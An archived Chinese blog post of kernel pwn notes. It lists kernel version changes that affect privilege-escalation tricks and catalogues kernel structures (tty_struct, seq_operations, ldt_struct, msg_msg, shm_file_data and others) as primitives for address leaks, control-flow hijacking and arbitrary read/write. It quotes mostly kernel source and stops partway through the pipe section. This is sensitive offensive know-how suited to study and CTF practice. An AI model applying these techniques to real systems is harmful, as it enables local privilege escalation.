---
title: kernel小记
author: ixout
blog_name: ixout's blog
blog_url: https://ixout.github.io/
source_url: https://ixout.github.io/posts/57127
published_at: '2024-03-22'
archived_at: '2027-01-01'
category: 03-binary-reverse
tags:
- pwn
summary: 简单记一些东西
license: 版权归原作者所有
content_hash: sha256:2dbb0b2548583a1fe4ebcbae8ea1efc6390e3046b01a1e751e88c3fe7e2c369a
---

> **原文标题**：kernel小记
> **作者 / 博客**：ixout（[ixout's blog](https://ixout.github.io/)）
> **原文链接**：<https://ixout.github.io/posts/57127>
> **发布日期**：2024-03-22 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 版本相关

## 过时

### prepare_kernel_cred(NULL)

**过时版本:6.2**

自从**内核版本 6.2** 起，`prepare_kernel_cred(NULL)` 将**不再拷贝 init_cred，而是将其视为一个运行时错误并返回 NULL**，这使得这种提权方法**无法再应用于 6.2 及更高版本的内核：**

```c
struct cred *prepare_kernel_cred(struct task_struct *daemon)
{
    const struct cred *old;
    struct cred *new;

    if (WARN_ON_ONCE(!daemon))
        return NULL;

    new = kmem_cache_alloc(cred_jar, GFP_KERNEL);
    if (!new)
        return NULL;
```

### UAF cred_jar

**过时版本:4.5**

从4.5版本开始,我们已无法直接分配到 cred_jar 中的 object**，这是因为 cred_jar 在创建时设置了 `SLAB_ACCOUNT` 标记，在 `CONFIG_MEMCG_KMEM=y` 时(默认开启)**cred_jar 不会再与相同大小的 kmalloc-192 进行合并

```c
void __init cred_init(void)
{
    /* allocate a slab in which we can store credentials */
    cred_jar = kmem_cache_create("cred_jar", sizeof(struct cred), 0,
            SLAB_HWCACHE_ALIGN|SLAB_PANIC|SLAB_ACCOUNT, NULL);
}
```

### pt_regs

**过时版本:5.13**

**在5.13,内核入栈时添加了一个偏移值,这意味着 pt_regs 与我们触发劫持内核执行流时的栈间偏移值不再是固定值**：

```c
diff --git a/arch/x86/entry/common.c b/arch/x86/entry/common.c
index 4efd39aacb9f2..7b2542b13ebd9 100644
--- a/arch/x86/entry/common.c
+++ b/arch/x86/entry/common.c
@@ -38,6 +38,7 @@
 #ifdef CONFIG_X86_64
 __visible noinstr void do_syscall_64(unsigned long nr, struct pt_regs *regs)
 {
+    add_random_kstack_offset();
     nr = syscall_enter_from_user_mode(regs, nr);

     instrumentation_begin();
```

### userfaultfd

**过时版本:5.11**

在大概`5.11`版本前后,由于变量`sysctl_unprivileged_userfaultfd`不再被初识赋值为1,使得userfaultfd不再能被非root用户使用

```c
//before
static int sysctl_unprivileged_userfaultfd __read_mostly=1;
//now:
static int sysctl_unprivileged_userfaultfd __read_mostly;
```

## 引入

### KPTI

Linux 4.15 中引入了 KPTI 机制，并且该机制被反向移植到了 Linux 4.14.11，4.9.75，4.4.110

# 结构体

## tty_struct

**申请obj大小:1k**

**GFP_KERNEL_ACCOUNT:是**

**功能:.text泄露|直接映射区泄露|劫持流**

---

打开一个 tty 设备文件时,内核最终会调用 `alloc_tty_struct()` 来分配一个 `tty_struct` 结构体

一般情况下,我们选择打开`/dev/ptmx`文件来**分配**一个`tty_struct`结构体

关闭该文件即可**释放**

```c
fd=open("/dev/ptmx");//分配
close(fd);//释放
```

该结构体定义于 `include/linux/tty.h` 中，如下：

```c
/**
 * struct tty_struct - state associated with a tty while open
 *
 * @flow.lock: lock for flow members
 * @flow.stopped: tty stopped/started by tty_stop/tty_start
 * @flow.tco_stopped: tty stopped/started by TCOOFF/TCOON ioctls (it has
 *              precedense over @flow.stopped)
 * @flow.unused: alignment for Alpha, so that no members other than @flow.* are
 *         modified by the same 64b word store. The @flow's __aligned is
 *         there for the very same reason.
 * @ctrl.lock: lock for ctrl members
 * @ctrl.pgrp: process group of this tty (setpgrp(2))
 * @ctrl.session: session of this tty (setsid(2)). Writes are protected by both
 *          @ctrl.lock and legacy mutex, readers must use at least one of
 *          them.
 * @ctrl.pktstatus: packet mode status (bitwise OR of TIOCPKT_* constants)
 * @ctrl.packet: packet mode enabled
 *
 * All of the state associated with a tty while the tty is open. Persistent
 * storage for tty devices is referenced here as @port in struct tty_port.
 */
struct tty_struct {
    int    magic;//掩码0x5401
    struct kref kref;
    struct device *dev;    /* class device or NULL (e.g. ptys, serdev) */
    struct tty_driver *driver;
    const struct tty_operations *ops;
    int index;

    /* Protects ldisc changes: Lock tty not pty */
    struct ld_semaphore ldisc_sem;
    struct tty_ldisc *ldisc;

    struct mutex atomic_write_lock;
    struct mutex legacy_mutex;
    struct mutex throttle_mutex;
    struct rw_semaphore termios_rwsem;
    struct mutex winsize_mutex;
    /* Termios values are protected by the termios rwsem */
    struct ktermios termios, termios_locked;
    char name[64];
    unsigned long flags;
    int count;
    struct winsize winsize;        /* winsize_mutex */

    struct {
        spinlock_t lock;
        bool stopped;
        bool tco_stopped;
        unsigned long unused[0];
    } __aligned(sizeof(unsigned long)) flow;

    struct {
        spinlock_t lock;
        struct pid *pgrp;
        struct pid *session;
        unsigned char pktstatus;
        bool packet;
        unsigned long unused[0];
    } __aligned(sizeof(unsigned long)) ctrl;

    int hw_stopped;
    unsigned int receive_room;    /* Bytes free for queue */
    int flow_change;

    struct tty_struct *link;
    struct fasync_struct *fasync;
    wait_queue_head_t write_wait;
    wait_queue_head_t read_wait;
    struct work_struct hangup_work;
    void *disc_data;
    void *driver_data;
    spinlock_t files_lock;        /* protects tty_files list */
    struct list_head tty_files;

#define N_TTY_BUF_SIZE 4096

    int closing;
    unsigned char *write_buf;
    int write_cnt;
    /* If the tty has a pending do_SAK, queue it here - akpm */
    struct work_struct SAK_work;
    struct tty_port *port;
} __randomize_layout;

/* Each of a tty's open files has private_data pointing to tty_file_private */
struct tty_file_private {
    struct tty_struct *tty;
    struct file *file;
    struct list_head list;
};

/* tty magic number */
#define TTY_MAGIC        0x5401
```

`tty_struct`中ops对应的`tty_operations`结构体,定义于`/include/linux/tty_driver.h` 中

```c
struct tty_operations {
    struct tty_struct * (*lookup)(struct tty_driver *driver,
            struct file *filp, int idx);
    int  (*install)(struct tty_driver *driver, struct tty_struct *tty);
    void (*remove)(struct tty_driver *driver, struct tty_struct *tty);
    int  (*open)(struct tty_struct * tty, struct file * filp);
    void (*close)(struct tty_struct * tty, struct file * filp);
    void (*shutdown)(struct tty_struct *tty);
    void (*cleanup)(struct tty_struct *tty);
    int  (*write)(struct tty_struct * tty,
              const unsigned char *buf, int count);
    int  (*put_char)(struct tty_struct *tty, unsigned char ch);
    void (*flush_chars)(struct tty_struct *tty);
    unsigned int (*write_room)(struct tty_struct *tty);
    unsigned int (*chars_in_buffer)(struct tty_struct *tty);
    int  (*ioctl)(struct tty_struct *tty,
            unsigned int cmd, unsigned long arg);
    long (*compat_ioctl)(struct tty_struct *tty,
                 unsigned int cmd, unsigned long arg);
    void (*set_termios)(struct tty_struct *tty, struct ktermios * old);
    void (*throttle)(struct tty_struct * tty);
    void (*unthrottle)(struct tty_struct * tty);
    void (*stop)(struct tty_struct *tty);
    void (*start)(struct tty_struct *tty);
    void (*hangup)(struct tty_struct *tty);
    int (*break_ctl)(struct tty_struct *tty, int state);
    void (*flush_buffer)(struct tty_struct *tty);
    void (*set_ldisc)(struct tty_struct *tty);
    void (*wait_until_sent)(struct tty_struct *tty, int timeout);
    void (*send_xchar)(struct tty_struct *tty, char ch);
    int (*tiocmget)(struct tty_struct *tty);
    int (*tiocmset)(struct tty_struct *tty,
            unsigned int set, unsigned int clear);
    int (*resize)(struct tty_struct *tty, struct winsize *ws);
    int (*get_icount)(struct tty_struct *tty,
                struct serial_icounter_struct *icount);
    int  (*get_serial)(struct tty_struct *tty, struct serial_struct *p);
    int  (*set_serial)(struct tty_struct *tty, struct serial_struct *p);
    void (*show_fdinfo)(struct tty_struct *tty, struct seq_file *m);
#ifdef CONFIG_CONSOLE_POLL
    int (*poll_init)(struct tty_driver *driver, int line, char *options);
    int (*poll_get_char)(struct tty_driver *driver, int line);
    void (*poll_put_char)(struct tty_driver *driver, int line, char ch);
#endif
    int (*proc_show)(struct seq_file *, void *);
} __randomize_layout;
```

## seq_operations

**申请obj大小:32**

**GFP_KERNEL_ACCOUNT:是**

**功能:.text泄露|劫持流**

当打开`/proc/id/stat`文件时,会分配一个`seq_operations`结构体,定义如下

```c
struct seq_operations {
    void * (*start) (struct seq_file *m, loff_t *pos);
    void (*stop) (struct seq_file *m, void *v);
    void * (*next) (struct seq_file *m, void *v, loff_t *pos);
    int (*show) (struct seq_file *m, void *v);
};
```

只包含四个函数指针,显然可以用来劫持执行流和泄露地址

一般选择打开`/proc/self/stat`来**分配**该结构体,同样关闭即可**释放**

```c
fd=open("/proc/self/stat");//分配
close(fd);//释放
```

当我们 read 一个 stat 文件时，内核会调用其 proc_ops 的 `proc_read_iter` 指针，其默认值为 `seq_read_iter()` 函数，定义于 `fs/seq_file.c` 中，注意到有如下逻辑：

```c
ssize_t seq_read_iter(struct kiocb *iocb, struct iov_iter *iter)
{
    struct seq_file *m = iocb->ki_filp->private_data;
    //...
    p = m->op->start(m, &m->index);
    //...
```

即其会调用 seq_operations 中的 start 函数指针，那么**我们只需要控制 seq_operations->start 后再读取对应 stat 文件便能控制内核执行流**

## ldt_struct

**申请obj大小:32[slab]||16[slub]**

**GFP_KERNEL_ACCOUNT:否**

**功能:任意读|任意写**

ldt 即**局部段描述符表**(**Local Descriptor Table**)，其中存放着**进程的**段描述符，段寄存器当中存放着的段选择子便是段描述符表中段描述符的索引

定义如下(`/arch/x86/include/asm/mmu_context.h`)

```c
/*
 * ldt_structs can be allocated, used, and freed, but they are never
 * modified while live.
 */
struct ldt_struct {
	/*
	 * Xen requires page-aligned LDTs with special permissions.  This is
	 * needed to prevent us from installing evil descriptors such as
	 * call gates.  On native, we could merge the ldt_struct and LDT
	 * allocations, but it's not worth trying to optimize.
	 */
	struct desc_struct	*entries;
	unsigned int		nr_entries;

	/*
	 * If PTI is in use, then the entries array is not mapped while we're
	 * in user mode.  The whole array will be aliased at the addressed
	 * given by ldt_slot_va(slot).  We use two slots so that we can allocate
	 * and map, and enable a new LDT without invalidating the mapping
	 * of an older, still-in-use LDT.
	 *
	 * slot will be -1 if this LDT doesn't have an alias mapping.
	 */
	int			slot;
};
```

结构体大小是`0x10`,slub中会在`kmalloc-16`申请,slab则会在`kmalloc-32`申请

entries指向一个数组

nr_entries记录着数组的数量

`struct desc_struct`即使段描述符,定义如下(`/arch/x86/include/asm/desc_defs.h`),暂时不管他

```c
/* 8 byte segment descriptor */
struct desc_struct {
	u16	limit0;
	u16	base0;
	u16	base1: 8, type: 4, s: 1, dpl: 2, p: 1;
	u16	limit1: 4, avl: 1, l: 1, d: 1, g: 1, base2: 8;
} __attribute__((packed));
```

Linux 提供 `modify_ldt` 系统调用，通过该系统调用可以**获取或修改当前进程的 LDT**

```c
SYSCALL_DEFINE3(modify_ldt, int , func , void __user * , ptr ,
		unsigned long , bytecount)
{
	int ret = -ENOSYS;

	switch (func) {
	case 0:
		ret = read_ldt(ptr, bytecount);
		break;
	case 1:
		ret = write_ldt(ptr, bytecount, 1);
		break;
	case 2:
		ret = read_default_ldt(ptr, bytecount);
		break;
	case 0x11:
		ret = write_ldt(ptr, bytecount, 0);
		break;
	}
	/*
	 * The SYSCALL_DEFINE() macros give us an 'unsigned long'
	 * return type, but tht ABI for sys_modify_ldt() expects
	 * 'int'.  This cast gives us an int-sized value in %rax
	 * for the return code.  The 'unsigned' is necessary so
	 * the compiler does not try to sign-extend the negative
	 * return codes into the high half of the register when
	 * taking the value from int->long.
	 */
	return (unsigned int)ret;
}
```

### read_ldt

```c
static int read_ldt(void __user *ptr, unsigned long bytecount)
{
	struct mm_struct *mm = current->mm;
	unsigned long entries_size;
	int retval;

	down_read(&mm->context.ldt_usr_sem);

	if (!mm->context.ldt) {
		retval = 0;
		goto out_unlock;
	}

	if (bytecount > LDT_ENTRY_SIZE * LDT_ENTRIES)
		bytecount = LDT_ENTRY_SIZE * LDT_ENTRIES;

	entries_size = mm->context.ldt->nr_entries * LDT_ENTRY_SIZE;
	if (entries_size > bytecount)
		entries_size = bytecount;

	if (copy_to_user(ptr, mm->context.ldt->entries, entries_size)) {
		retval = -EFAULT;
		goto out_unlock;
	}

	if (entries_size != bytecount) {
		/* Zero-fill the rest and pretend we read bytecount bytes. */
		if (clear_user(ptr + entries_size, bytecount - entries_size)) {
			retval = -EFAULT;
			goto out_unlock;
		}
	}
	retval = bytecount;

out_unlock:
	up_read(&mm->context.ldt_usr_sem);
	return retval;
}
```

其中两个常量宏的定义如下

```c
/* Maximum number of LDT entries supported. */
#define LDT_ENTRIES	8192
/* The size of each LDT entry. */
#define LDT_ENTRY_SIZE	8
```

重点看

```c
if (copy_to_user(ptr, mm->context.ldt->entries, entries_size)) {
	retval = -EFAULT;
	goto out_unlock;
}
```

如果我们能够修改ldt结构的entries结构,便能够做到任意读

并且copy_from_user和copy_to_user的返回值均是未成功copy的数量,可以以此判断是否命中

#### 大范围搜索内存

不过就算read_ldt能够帮助我们搜索内存,但是仍然无法完全避免`hardened usercopy`的影响

但观察 fork 系统调用的源码，我们可以发现如下执行链：

```c
sys_fork()
    kernel_clone()
        copy_process()
            copy_mm()
                dup_mm()
                    dup_mmap()
                        arch_dup_mmap()
                            ldt_dup_context()
```

ldt_dup_context() 定义于 `arch/x86/kernel/ldt.c` 中，逻辑如下：

```c
/*
 * Called on fork from arch_dup_mmap(). Just copy the current LDT state,
 * the new task is not running, so nothing can be installed.
 */
int ldt_dup_context(struct mm_struct *old_mm, struct mm_struct *mm)
{
    //...

    memcpy(new_ldt->entries, old_mm->context.ldt->entries,
           new_ldt->nr_entries * LDT_ENTRY_SIZE);

       //...
}
```

其中`new_ldt->nr_entries`由`old_ldt->nr_entries`赋值

在这里会通过 memcpy 将父进程的 ldt->entries 拷贝给子进程，**是完全处在内核中的操作**,因此能够绕过`hardened usercopy`的检查

当父进程设置目标地址后,再打开子进程,便会将目标地址处的内容复制到子进程的ldt中,之后再使用read_ldt便能够直接读取

### write_ldt

```c
static int write_ldt(void __user *ptr, unsigned long bytecount, int oldmode)
{
	struct mm_struct *mm = current->mm;
	struct ldt_struct *new_ldt, *old_ldt;
	unsigned int old_nr_entries, new_nr_entries;
	struct user_desc ldt_info;
	struct desc_struct ldt;
	int error;

	error = -EINVAL;
	if (bytecount != sizeof(ldt_info))
		goto out;
	error = -EFAULT;
	if (copy_from_user(&ldt_info, ptr, sizeof(ldt_info)))
		goto out;

	error = -EINVAL;
	if (ldt_info.entry_number >= LDT_ENTRIES)
		goto out;
	if (ldt_info.contents == 3) {
		if (oldmode)
			goto out;
		if (ldt_info.seg_not_present == 0)
			goto out;
	}

	if ((oldmode && !ldt_info.base_addr && !ldt_info.limit) ||
	    LDT_empty(&ldt_info)) {
		/* The user wants to clear the entry. */
		memset(&ldt, 0, sizeof(ldt));
	} else {
		if (!IS_ENABLED(CONFIG_X86_16BIT) && !ldt_info.seg_32bit) {
			error = -EINVAL;
			goto out;
		}

		fill_ldt(&ldt, &ldt_info);
		if (oldmode)
			ldt.avl = 0;
	}

	if (down_write_killable(&mm->context.ldt_usr_sem))
		return -EINTR;

	old_ldt       = mm->context.ldt;
	old_nr_entries = old_ldt ? old_ldt->nr_entries : 0;
	new_nr_entries = max(ldt_info.entry_number + 1, old_nr_entries);

	error = -ENOMEM;
	new_ldt = alloc_ldt_struct(new_nr_entries);
	if (!new_ldt)
		goto out_unlock;

	if (old_ldt)
		memcpy(new_ldt->entries, old_ldt->entries, old_nr_entries * LDT_ENTRY_SIZE);

	new_ldt->entries[ldt_info.entry_number] = ldt;
	finalize_ldt_struct(new_ldt);

	/*
	 * If we are using PTI, map the new LDT into the userspace pagetables.
	 * If there is already an LDT, use the other slot so that other CPUs
	 * will continue to use the old LDT until install_ldt() switches
	 * them over to the new LDT.
	 */
	error = map_ldt_struct(mm, new_ldt, old_ldt ? !old_ldt->slot : 0);
	if (error) {
		/*
		 * This only can fail for the first LDT setup. If an LDT is
		 * already installed then the PTE page is already
		 * populated. Mop up a half populated page table.
		 */
		if (!WARN_ON_ONCE(old_ldt))
			free_ldt_pgtables(mm);
		free_ldt_struct(new_ldt);
		goto out_unlock;
	}

	install_ldt(mm, new_ldt);
	unmap_ldt_struct(mm, old_ldt);
	free_ldt_struct(old_ldt);
	error = 0;

out_unlock:
	up_write(&mm->context.ldt_usr_sem);
out:
	return error;
}
```

我们主要关注

```c
new_ldt = alloc_ldt_struct(new_nr_entries);
if (!new_ldt)
	goto out_unlock;
if (old_ldt)
	memcpy(new_ldt->entries, old_ldt->entries, old_nr_entries * LDT_ENTRY_SIZE);
new_ldt->entries[ldt_info.entry_number] = ldt;
```

`new_ldt`是新申请出来的object,在alloc之后memcpy之前有一个窗口期,若是我么能够在这期间竞争修改`new_ldt->entries`,那么便能够做到任意写,不过这个窗口期比较短,实际运用成功率较低

但我们还可以注意到`new_ldt->entries[ldt_info.entry_number] = ldt;`这一句,memcpy函数拷贝的长度是`old_nr_entries * LDT_ENTRY_SIZE`

这个数据量相对较大,那么如果能够在memcpy函数执行的过程中通过竞争修改`new_ldt->entries`,也能够做到小范围的任意写

至于任意写的值其实也并不是完全受我们控制,不过可以根据我们传入的结构体,在一定程度上进行控制(具体可以看这个函数的完整流程)

我们需要传入的结构体的定义如下,新的ldt一定程度上受这个结构体控制,可以根据要求更改

```c
/*
 * Note on 64bit base and limit is ignored and you cannot set DS/ES/CS
 * not to the default values if you still want to do syscalls. This
 * call is more for 32bit mode therefore.
 */
struct user_desc {
	unsigned int  entry_number;
	unsigned int  base_addr;
	unsigned int  limit;
	unsigned int  seg_32bit:1;
	unsigned int  contents:2;
	unsigned int  read_exec_only:1;
	unsigned int  limit_in_pages:1;
	unsigned int  seg_not_present:1;
	unsigned int  useable:1;
#ifdef __x86_64__
	/*
	 * Because this bit is not present in 32-bit user code, user
	 * programs can pass uninitialized values here.  Therefore, in
	 * any context in which a user_desc comes from a 32-bit program,
	 * the kernel must act as though lm == 0, regardless of the
	 * actual value.
	 */
	unsigned int  lm:1;
#endif
};
```

## setxattr

**申请obj大小:任意**

**GFP_KERNEL_ACCOUNT:否**

**功能:堆占位**

观察 setxattr 源码，发现如下调用链：

```
SYS_setxattr()
    path_setxattr()
        setxattr()
```

在 `setxattr()` 函数中有如下逻辑：

```c
static long
setxattr(struct dentry *d, const char __user *name, const void __user *value,
     size_t size, int flags)
{
    //...
        kvalue = kvmalloc(size, GFP_KERNEL);
        if (!kvalue)
            return -ENOMEM;
        if (copy_from_user(kvalue, value, size)) {

    //,..

    kvfree(kvalue);

    return error;
}
```

这里的 value 和 size 都是由我们来指定的，即**我们可以分配任意大小的 object 并向其中写入内容，之后该对象会被释放掉**

使用时按照以下格式,其中第一个字符串需要是本进程的文件路径,第二个字符串任意

```c
setxattr("/tmp/exp", "abcdefg", &buf,len,0);
```

**通常需要配合 userfaultfd 系统调用**完成进一步的利用

## shm_file_data

**申请obj大小:32**

**GFP_KERNEL_ACCOUNT:否**

**功能:.text泄露**

这个结构体主要是用于泄露内核基址的

```c
struct shm_file_data {
	int id;
	struct ipc_namespace *ns;
	struct file *file;
	const struct vm_operations_struct *vm_ops;
};
```

大小为`0x20`,从kmalloc-32中分配

其中的 ns字段和vm_ops字段皆指向内核的`.text`段中

file字段位于内核线性映射区,能够泄露内核堆地址

有四个相关函数`shmget`、`shmat`、`shmctl`、`shmdt`

### 分配

使用 `shmget` 系统调用可以获得一个共享内存对象，随后要使用 `shmat` 系统调用将共享内存对象映射到进程的地址空间

**shmget**

```c
SYSCALL_DEFINE3(shmget, key_t, key, size_t, size, int, shmflg)
{
	return ksys_shmget(key, size, shmflg);
}
```

一般这样调用,key可以是任意整型,返回一个shmid

`shm_id = shmget(114514, 0x1000, SHM_R | SHM_W | IPC_CREAT);`

**shmat**

```c
SYSCALL_DEFINE3(shmat, int, shmid, char __user *, shmaddr, int, shmflg)
{
	unsigned long ret;
	long err;

	err = do_shmat(shmid, shmaddr, shmflg, &ret, SHMLBA);
	if (err)
		return err;
	force_successful_syscall_return();
	return (long)ret;
}
```

在do_shmat中会分配一个shm_file_data结构体

```c
long do_shmat(int shmid, char __user *shmaddr, int shmflg,
          ulong *raddr, unsigned long shmlba)
{
//...

    struct shm_file_data *sfd;

//...

    sfd = kzalloc(sizeof(*sfd), GFP_KERNEL);
//...
    file->private_data = sfd;
```

### 释放

`shmdt` 系统调用用以断开与共享内存对象的连接，观察其源码，发现其会调用 `ksys_shmdt()` 函数，注意到如下调用链：

```
SYS_shmdt()
    ksys_shmdt()
        do_munmap()
            remove_vma_list()
                remove_vma()
```

其中有着这样一条代码：

```c
static struct vm_area_struct *remove_vma(struct vm_area_struct *vma)
{
    struct vm_area_struct *next = vma->vm_next;

    might_sleep();
    if (vma->vm_ops && vma->vm_ops->close)
        vma->vm_ops->close(vma);
    //...
```

在这里调用了该 vma 的 vm_ops 对应的 close 函数，我们将目光重新放回共享内存对应的 vma 的初始化的流程当中，在 shmat() 中注意到如下逻辑：

```c
long do_shmat(int shmid, char __user *shmaddr, int shmflg,
          ulong *raddr, unsigned long shmlba)
{
//...
sfd = kzalloc(sizeof(*sfd), GFP_KERNEL);
    if (!sfd) {
        fput(base);
        goto out_nattch;
    }

    file = alloc_file_clone(base, f_flags,
              is_file_hugepages(base) ?
                &shm_file_operations_huge :
                &shm_file_operations);
```

在这里调用了 `alloc_file_clone()` 函数，其会调用 `alloc_file()` 函数将第三个参数赋值给新的 file 结构体的 f_op 域，在这里是 `shm_file_operations` 或 `shm_file_operations_huge`，定义于 `/ipc/shm.c` 中，如下：

```c
static const struct file_operations shm_file_operations = {
    .mmap        = shm_mmap,
    .fsync        = shm_fsync,
    .release    = shm_release,
    .get_unmapped_area    = shm_get_unmapped_area,
    .llseek        = noop_llseek,
    .fallocate    = shm_fallocate,
};

/*
 * shm_file_operations_huge is now identical to shm_file_operations,
 * but we keep it distinct for the sake of is_file_shm_hugepages().
 */
static const struct file_operations shm_file_operations_huge = {
    .mmap        = shm_mmap,
    .fsync        = shm_fsync,
    .release    = shm_release,
    .get_unmapped_area    = shm_get_unmapped_area,
    .llseek        = noop_llseek,
    .fallocate    = shm_fallocate,
};
```

在这里对于关闭 shm 文件，对应的是 `shm_release` 函数，如下：

```c
static int shm_release(struct inode *ino, struct file *file)
{
    struct shm_file_data *sfd = shm_file_data(file);

    put_ipc_ns(sfd->ns);
    fput(sfd->file);
    shm_file_data(file) = NULL;
    kfree(sfd);
    return 0;
}
```

即当我们进行 shmdt 系统调用时便可以释放 `shm_file_data` 结构体

## msg

**申请obj大小:64-4k**

**GFP_KERNEL_ACCOUNT:是**

**功能:任意读|任意写|堆喷**

在 Linux kernel 中有着一组 system V 消息队列相关的系统调用：

- msgget：创建一个消息队列
- msgsnd：向指定消息队列发送消息
- msgrcv：从指定消息队列接接收消息

**msgget**

其中msgget用于创建一个消息队列时

```c
int msgget(key_t key, int msgflag)
```

- key:值为函数ftok的返回值或`IPC_PRIVATE`，若为`IPC_PRIVATE`则直接创建新的消息队列
- msgflag:`IPC_CREAT`:创建新的消息队列。 `IPC_EXCL`:与`IPC_CREAT`一同使用，表示如果要创建的消息队列已经存在，则返回错误。(`IPC_EXCL`没有什么实质性的意义，但是可以帮我们确定是新建了消息队列而不是返回已经存在的消息队列) `IPC_NOWAIT`:读写消息队列要求无法满足时，不阻塞。返回值： 调用成功返回队列标识符,否则返回-1. 其中该参数需要配合权限控制符，例如`0666|IPC_CREAT`

在内核空间中会创建一个 `msg_queue` 结构体,其表示一个消息队列：

```c
/* one msq_queue structure for each present queue on the system */
struct msg_queue {
	struct kern_ipc_perm q_perm;
	time64_t q_stime;		/* last msgsnd time */
	time64_t q_rtime;		/* last msgrcv time */
	time64_t q_ctime;		/* last change time */
	unsigned long q_cbytes;		/* current number of bytes on queue */
	unsigned long q_qnum;		/* number of messages in queue */
	unsigned long q_qbytes;		/* max number of bytes on queue */
	struct pid *q_lspid;		/* pid of last msgsnd */
	struct pid *q_lrpid;		/* last receive pid */

	struct list_head q_messages;
	struct list_head q_receivers;
	struct list_head q_senders;
} __randomize_layout;
```

**msgsnd**

```c
int msgsnd(int msqid, const void *msgp, size_t msgsz, int msgflg)
```

- msqid:队列标识符
- msgp:指向发送的消息,消息的前八个字节必须是msgtyp(值可以自定义),后面跟真正的消息
- msgsz:真正的消息长度
- msgflg:标志位
  - 0:消息队列满时,msgsnd阻塞直到消息能够写入消息队列
  - IPC_NOWAIT:消息队列满时不等待立即返回
  - IPC_NOERROR:若发送的消息长度大于msgsz,则截断

msgsnd 系统调用在指定消息队列上发送一条指定大小的 message 时，会建立`msg_msg`结构体。

```c
/* one msg_msg structure for each message */
struct msg_msg {
	struct list_head m_list;
	long m_type;
	size_t m_ts;		/* message text size */
	struct msg_msgseg *next;
	void *security;
	/* the actual message follows immediately */
};
```

在内核当中这两个结构体形成一个如下结构的循环双向链表：

![](./images/01.webp)

若是消息队列中只有一个消息则是这样:

![](./images/02.webp)

虽然 `msg_queue` 的大小基本上是固定的，但是 `msg_msg` 作为承载消息的本体**其大小是可以随着消息大小的改变而进行变动的**，去除掉 msg_msg 结构体本身的 0x30 字节的部分（或许可以称之为 header）**剩余的部分都用来存放用户数据**，因此内核分配的 object 的大小是跟随着我们发送的 message 的大小进行变动的

而当我们单次发送**大于【一个页面大小 - header size】**大小的消息时，内核会额外补充添加 `msg_msgseg` 结构体，其与 `msg_msg` 之间形成如下单向链表结构：

![](./images/03.webp)

同样地，单个 `msg_msgseg` 的大小最大为一个页面大小，因此超出这个范围的消息内核会额外补充上更多的 `msg_msgseg` 结构体

**msgrcv**

```c
ssize_t msgrcv(int msqid, void *msgp, size_t msgsz, long msgtyp,int msgflg)
```

- msgqid:消息队列标识符
- msgp:存放消息的结构体,消息类型msgtyp也会放到这里
- msgsz:接收消息长度,不包含消息类型
- msgtyp:
  - 0:接收第一个消息
  - >0:接收消息类型等于msgtyp的第一个函数
  - <0:返回队列中消息类型值小于或等于 msgtyp 绝对值的消息，如果这种消息有若干个，则取类型值最小的消息
- msgflg:
  - 0：msgrcv() 调用阻塞直到接收消息成功为止
  - MSG_NOERROR：若返回的消息字节数比 nbytes 字节数多,则消息就会截短到 nbytes 字节，且不通知消息发送进程
  - MSG_COPY：读取但不释放，当我们在调用 msgrcv 接收消息时，相应的 msg_msg 链表便会被释放，当我们在调用 msgrcv 时若设置了 `MSG_COPY` 标志位，则内核会将 message 拷贝一份后再拷贝到用户空间，原双向链表中的 message 并不会被 unlink,从而我们便可以**多次重复地读取同一个** `msg_msg` 链条中数据
  - IPC_NOWAIT：调用进程会立即返回，若没有收到消息则立即返回 -1

**MSG_COPY**

`MSG_COPY`位为1的时候,在`find_msg`中会返回`msg_msg`双向循环链表中，第`msgtyp`个`msg_msg`，也就是返回第`msgtyp`条消息，而不是根据`msgtyp`去和`msg->m_type`进行匹配

此外必须同时搭配`IPC_NOWAIT`标志

对于 `MSG_COPY` 而言，数据的拷贝使用的是 `copy_msg()` 函数，其会比对**源消息的 m_ts 是否大于存储拷贝的消息的 m_ts ，若大于则拷贝失败**，而后者则为我们传入 `msgrcv()` 的 `msgsz`，因此若我们仅读取单条消息则需要保证**后者大于相等前者**

```c
struct msg_msg *copy_msg(struct msg_msg *src, struct msg_msg *dst)
{
	struct msg_msgseg *dst_pseg, *src_pseg;
	size_t len = src->m_ts;
	size_t alen;

	if (src->m_ts > dst->m_ts)// 有个 size 检查
		return ERR_PTR(-EINVAL);

	alen = min(len, DATALEN_MSG);
	memcpy(dst + 1, src + 1, alen);

	for (dst_pseg = dst->next, src_pseg = src->next;
	     src_pseg != NULL;//以源 msg 链表尾为终止
	     dst_pseg = dst_pseg->next, src_pseg = src_pseg->next) {

		len -= alen;
		alen = min(len, DATALEN_SEG);
		memcpy(dst_pseg + 1, src_pseg + 1, alen);
	}

	dst->m_type = src->m_type;
	dst->m_ts = src->m_ts;

	return dst;
}
```

---

**内存越界读**

在拷贝数据时对长度的判断主要依靠的是 `msg_msg->m_ts`，我们不难想到的是：若是我们能够控制一个 msg_msg 的 header，将其 m_sz 成员改为一个较大的数，我们就能够**越界读取出最多将近一张内存页大小的数据**

**任意地址读**

对于大于一张内存页的数据而言内核会在 msg_msg 的基础上再补充加上 msg_msgseg 结构体，形成一个单向链表，我们不难想到的是：若是我们能够同时劫持 `msg_msg->m_ts` 与 `msg_msg->next`，我们**便能够完成内核空间中的任意地址读**

但这个方法有一个缺陷，无论是 `MSG_COPY` 还是常规的接收消息，其拷贝消息的过程的判断主要依据还是单向链表的 next 指针，因此若我们需要完成对特定地址向后的一块区域的读取，**我们需要保证该地址上的数据为 NULL**

**任意地址写**

当我们调用 msgsnd 系统调用时，其会调用 `load_msg()` 将用户空间数据拷贝到内核空间中，首先是调用 `alloc_msg()` 分配 `msg_msg` 单向链表，之后才是正式的拷贝过程**，即空间的分配与数据的拷贝是分开进行的**

我们不难想到的是，**在拷贝时利用 userfaultfd/FUSE 将拷贝停下来，在子进程中篡改 msg_msg 的 next 指针，在恢复拷贝之后便会向我们篡改后的目标地址上写入数据，从而实现任意地址写**

## pipe

### pipe_inode_info

**申请obj大小:192**

**GFP_KERNEL_ACCOUNT:是**

**功能:泄露直接映射区地址**

在内核中，管道本质上是创建了一个**虚拟的 inode** 来表示的，对应的就是一个 `pipe_inode_info` 结构体（`inode->i_pipe`），其中包含了一个管道的所有信息，当我们创建一个管道时，内核会创建一个 VFS inode 与一个 pipe_inode_info 结构体：

```c
/**
 *	struct pipe_inode_info - a linux kernel pipe
 *	@mutex: mutex protecting the whole thing
 *	@rd_wait: reader wait point in case of empty pipe
